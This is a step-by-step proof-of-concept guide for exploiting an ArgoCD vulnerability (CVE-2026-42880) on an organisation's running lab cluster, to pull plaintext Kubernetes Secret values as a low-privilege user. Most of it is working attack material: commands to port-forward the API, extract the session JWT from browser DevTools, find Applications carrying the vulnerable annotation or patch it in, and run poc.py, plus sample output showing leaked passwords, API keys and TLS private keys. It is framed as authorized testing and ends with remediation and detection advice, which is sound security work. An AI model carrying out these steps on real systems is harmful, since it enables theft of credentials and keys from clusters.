# CVE-2026-42880 — PoC Guide for Existing Org Lab Clusters

> **For authorized security testing only. Run only on clusters you have explicit permission to test.**

---

## Overview

This guide lets you demonstrate CVE-2026-42880 against an **already-running ArgoCD installation** (such as an org lab cluster on v3.3.2) **without** the ArgoCD CLI and **without** admin credentials. Any authenticated ArgoCD user is sufficient.

| Field | Value |
|---|---|
| CVE | CVE-2026-42880 |
| CVSS | 9.6 (Critical) |
| Affected | ArgoCD 3.2.0 – 3.3.8 / 3.2.0 – 3.2.10 |
| Fixed in | **ArgoCD 3.3.9 / 3.2.11** |
| Your version | 3.3.2 — **vulnerable** |

---

## What You Actually Need

| Requirement | Notes |
|---|---|
| `kubectl` access to the lab cluster | Needed to port-forward the ArgoCD server and inspect Application annotations / Secret field-managers |
| A browser (Chrome or Edge) | Needed to complete the Okta SSO login and extract the JWT from DevTools |
| Python 3.x on your machine | No pip installs — `poc.py` uses only stdlib |
| `poc/poc.py` from this repo | Copy it to your machine |

You do **not** need: the ArgoCD CLI, admin credentials, or local ArgoCD username/password.

---

## How the Exploit Works (Quick Summary)

```
Attacker (any authed user)
  │
  ├─ GET  /api/v1/applications/<app>/managed-resources
  │       → lists every Secret the Application manages
  │
  └─ POST /application.ApplicationService/ServerSideDiff
          (for each Secret, with a manifest that omits the data field)
          → Kubernetes SSA dry-run returns real Secret.data values
          → ArgoCD returns them unmasked because removeWebhookMutation()
            is skipped when IncludeMutationWebhook=true is set
```

Two pre-conditions must both be true on the target Application:

1. The Application carries the annotation:
   ```
   argocd.argoproj.io/compare-options: IncludeMutationWebhook=true
   ```
2. At least one managed Secret is co-owned by a second SSA field-manager
   (in real clusters this is almost always true — `kube-controller-manager`
   co-owns every ServiceAccount token secret automatically).

---

## Step 1 — Confirm the Version is Vulnerable

```bash
kubectl get deployment argocd-server -n argocd \
  -o jsonpath='{.spec.template.spec.containers[0].image}'
```

Expected output:
```
quay.io/argoproj/argocd:v3.3.2
```

Versions 3.2.0 through 3.3.8 are all vulnerable. The fix shipped in 3.3.9 / 3.2.11.

---

## Step 2 — Expose the ArgoCD API on Localhost

ArgoCD's port 80 only issues HTTP 307 redirects. Always target port 443:

```bash
kubectl port-forward svc/argocd-server -n argocd 8080:443
```

Keep this terminal open for the remainder of the steps.
The ArgoCD API is now reachable at `https://localhost:8080` (self-signed TLS cert).

---

## Step 3 — Obtain a Bearer Token (Okta / OIDC)

Your ArgoCD is backed by **Okta**. The `/api/v1/session` username+password
endpoint only works for local ArgoCD accounts and does **not** accept Okta
credentials. Use the browser to complete the Okta SSO flow and extract the
token that ArgoCD issues after login.

---

### Method A — Browser Cookies via DevTools (primary method)

When ArgoCD uses OIDC/SSO (Okta), the session JWT is stored as an
**HTTP-only cookie** named `argocd.token` — **not** in localStorage.
The `view_preferences` key in localStorage is just UI state; ignore it.
HTTP-only cookies cannot be read by JavaScript but are fully visible in DevTools.

1. Open **`https://localhost:8080`** in Chrome or Edge
   (accept the self-signed cert warning — click **Advanced → Proceed**).
2. You are redirected to your Okta login page. Authenticate normally.
3. After Okta redirects you back to ArgoCD, open **DevTools** (`F12`).
4. Go to **Application** tab → **Cookies** (left sidebar) →
   click `https://localhost:8080`.
5. Find the row where **Name** = **`argocd.token`**.
6. Click that row and copy the full **Value** column.

```
Name          Value
argocd.token  eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...
```

That JWT is your bearer token for the PoC.

> **Why not localStorage?** ArgoCD sets `HttpOnly` on the cookie so that
> JavaScript cannot read it (XSS protection). DevTools bypasses that restriction
> — you can see and copy it there, but `document.cookie` in the console will not
> show it.

---

### Method B — Browser Network tab (fallback)

Use this if the cookie value appears blank or truncated in Method A.

1. Open **DevTools** (`F12`) → **Network** tab → tick **Preserve log**.
2. Clear existing entries, then navigate to **`https://localhost:8080`**.
3. Complete the Okta login flow.
4. In the Network tab, filter by **`auth/callback`**.
5. Click the `auth/callback` request → **Headers** tab →
   scroll to **Response Headers** → find `set-cookie`.
6. Copy the value of `argocd.token=` up to (not including) the first semicolon.

```
set-cookie: argocd.token=eyJhbGci...; Path=/; HttpOnly; SameSite=Lax
                          ^^^^^^^^^^^
                          copy this part only
```

Alternatively, open the **Response** tab of the same request — the body
contains a JSON object with a `"token"` field:
```json
{ "token": "eyJhbGci..." }
```

---

### Verify the token works

Use one of these two endpoints to verify the token.

**Option 1 — Session userinfo** (lightest call, returns your identity):
```bash
TOKEN="eyJhbGci..."   # paste your token here

curl -sk https://localhost:8080/api/v1/session/userinfo \
  -H "Authorization: Bearer $TOKEN" \
  | python -c "import sys,json; d=json.load(sys.stdin); print('loggedIn:', d.get('loggedIn'), '| user:', d.get('username'), '| groups:', d.get('groups',[]))"
```

Expected output:
```
loggedIn: True | user: you@example.com | groups: ['argocd-users', ...]
```

**Option 2 — List Applications** (confirms you have the `get` permission needed for the exploit):
```bash
curl -sk https://localhost:8080/api/v1/applications \
  -H "Authorization: Bearer $TOKEN" \
  | python -c "import sys,json; apps=json.load(sys.stdin).get('items',[]); print(f'Token valid. {len(apps)} application(s) visible.')"
```

Expected output:
```
Token valid. 5 application(s) visible.
```

If you get `{"message":"Unauthorized"}` or `{"loggedIn":false}`, the token has
expired — log out, log back in via Okta, and re-extract the cookie from DevTools.

---

## Step 4 — Find Applications with the Vulnerable Annotation

```bash
kubectl get applications -n argocd -o json \
  | python -c "
import sys, json
data = json.load(sys.stdin)
apps = data.get('items', [])
found = 0
for a in apps:
    name    = a['metadata']['name']
    project = a['spec'].get('project', 'default')
    ns      = a['spec'].get('destination', {}).get('namespace', '')
    ann     = a.get('metadata', {}).get('annotations', {})
    co      = ann.get('argocd.argoproj.io/compare-options', '')
    if 'IncludeMutationWebhook=true' in co:
        print(f'[VULNERABLE]  app={name}  project={project}  dest-ns={ns}')
        found += 1
if found == 0:
    print('[NONE FOUND]  No Applications have IncludeMutationWebhook=true')
    print('             See Step 4b to add the annotation to a test Application.')
"
```

Note down the `app` name and `project` values — you will need them in Step 6.

### Step 4b — Add the Annotation to a Test Application (if needed)

Skip this if Step 4 already found a vulnerable Application.

This requires **write access** to the Application object. If you only have read
access, ask the team that manages the Application to add it temporarily for testing.

```bash
kubectl patch application <APP_NAME> -n argocd --type=merge -p \
  '{"metadata":{"annotations":{"argocd.argoproj.io/compare-options":"IncludeMutationWebhook=true"}}}'
```

---

## Step 5 — Verify Secrets Have a Second Field Manager

The exploit only leaks values for Secrets whose `data` keys are owned by at
least one manager other than `argocd-controller`.

```bash
# Replace <APP_NAMESPACE> with the destination namespace of the Application
kubectl get secret -n <APP_NAMESPACE> -o json \
  | python -c "
import sys, json
items = json.load(sys.stdin).get('items', [])
for s in items:
    name     = s['metadata']['name']
    managers = [f['manager'] for f in s.get('metadata', {}).get('managedFields', [])]
    non_argo = [m for m in managers if 'argocd' not in m.lower()]
    if non_argo:
        print(f'[EXPLOITABLE]  {name}')
        print(f'               second managers: {non_argo}')
    else:
        print(f'[SOLE MANAGER] {name}  (only argocd-controller — data will not leak)')
"
```

**In real clusters, `kube-controller-manager` co-owns every ServiceAccount token
Secret automatically**, so at least those Secrets will always be exploitable once
the annotation pre-condition is met.

---

## Step 6 — Run the PoC

```bash
python poc.py <HOST:PORT> <TOKEN> <APP_NAME> <PROJECT> --tls
```

Concrete example (port-forwarded as in Step 2):

```bash
python poc.py localhost:8080 eyJhbGci... my-app default --tls
```

To scan every Application at once, loop over the names found in Step 4:

```bash
TOKEN="eyJhbGci..."    # your token from Step 3

for APP in app1 app2 app3; do
    echo "=== $APP ==="
    python poc.py localhost:8080 "$TOKEN" "$APP" default --tls
done
```

---

## Step 7 — Interpret the Output

### Secrets successfully extracted

```
[*] Fetching managed resources for app 'my-app' (project: default) ...
    [+] Found Secret  production/db-secret  (type=Opaque)
    [+] Found Secret  production/tls-cert   (type=kubernetes.io/tls)

[*] Attempting ServerSideDiff extraction on 2 secret(s) ...

  [!!!] EXTRACTED  production/db-secret  (Opaque)
        3/3 key(s) leaked:
          db-password: SuperSecretDBPass123!
          api-key: sk-live-abcdef1234567890
          jwt-secret: my-jwt-signing-secret-do-not-leak

  [!!!] EXTRACTED  production/tls-cert  (kubernetes.io/tls)
        2/2 key(s) leaked:
          tls.crt: -----BEGIN CERTIFICATE-----...
          tls.key: -----BEGIN EC PRIVATE KEY-----...

------------------------------------------------------------
[!!!] CRITICAL: 2 secret(s) with real plaintext values extracted.
```

This confirms the vulnerability. Include this output in your security report.

### No secrets extracted

```
[-] No plaintext values recovered (sole field-manager or annotation not set on app)
```

This means either:
- The annotation is missing → check Step 4 / Step 4b
- The Secret is sole-managed by argocd-controller → check Step 5

### HTTP 401 / permission denied

Your token has expired or does not have `get` on Applications. Refresh using Step 3.

---

## Step 8 — Clean Up After Testing

Remove the annotation you added (if you added it in Step 4b):

```bash
kubectl patch application <APP_NAME> -n argocd --type=json -p='[
  {
    "op":   "remove",
    "path": "/metadata/annotations/argocd.argoproj.io~1compare-options"
  }
]'
```

Stop the port-forward with `Ctrl+C` in the terminal running Step 2.

---

## Remediation

| Action | Detail |
|---|---|
| **Upgrade** | Update to ArgoCD **3.3.9** or **3.2.11** (or later). The fix unconditionally calls `hideSecretData()` in `ServerSideDiff` and removes the `ignoreMutationWebhook` bypass. |
| **Immediate workaround** | Audit all Applications for the `IncludeMutationWebhook=true` annotation and remove it where not strictly required. |
| **RBAC hardening** | The default `policy.default: role:readonly` gives every authenticated user `get` on Applications. Restrict this if your threat model requires it. |
| **Detection** | Alert on bursts of `POST /application.ApplicationService/ServerSideDiff` calls from a single account within a short window. |

---

## Differences vs. the minikube Lab

| Aspect | minikube lab (`README.md`) | This guide (org lab) |
|---|---|---|
| ArgoCD install | Installed by us (v3.3.6) | Already running (v3.3.2) |
| Credentials | Admin (local) | Any Okta-authenticated user |
| Token method | ArgoCD CLI `generate-token` | Browser DevTools → Cookies |
| Git daemon | We run one | Not needed |
| Second field-manager | We inject one | `kube-controller-manager` already present on SA token Secrets |
| Secrets | Synthetic demo secrets | Real cluster Secrets |
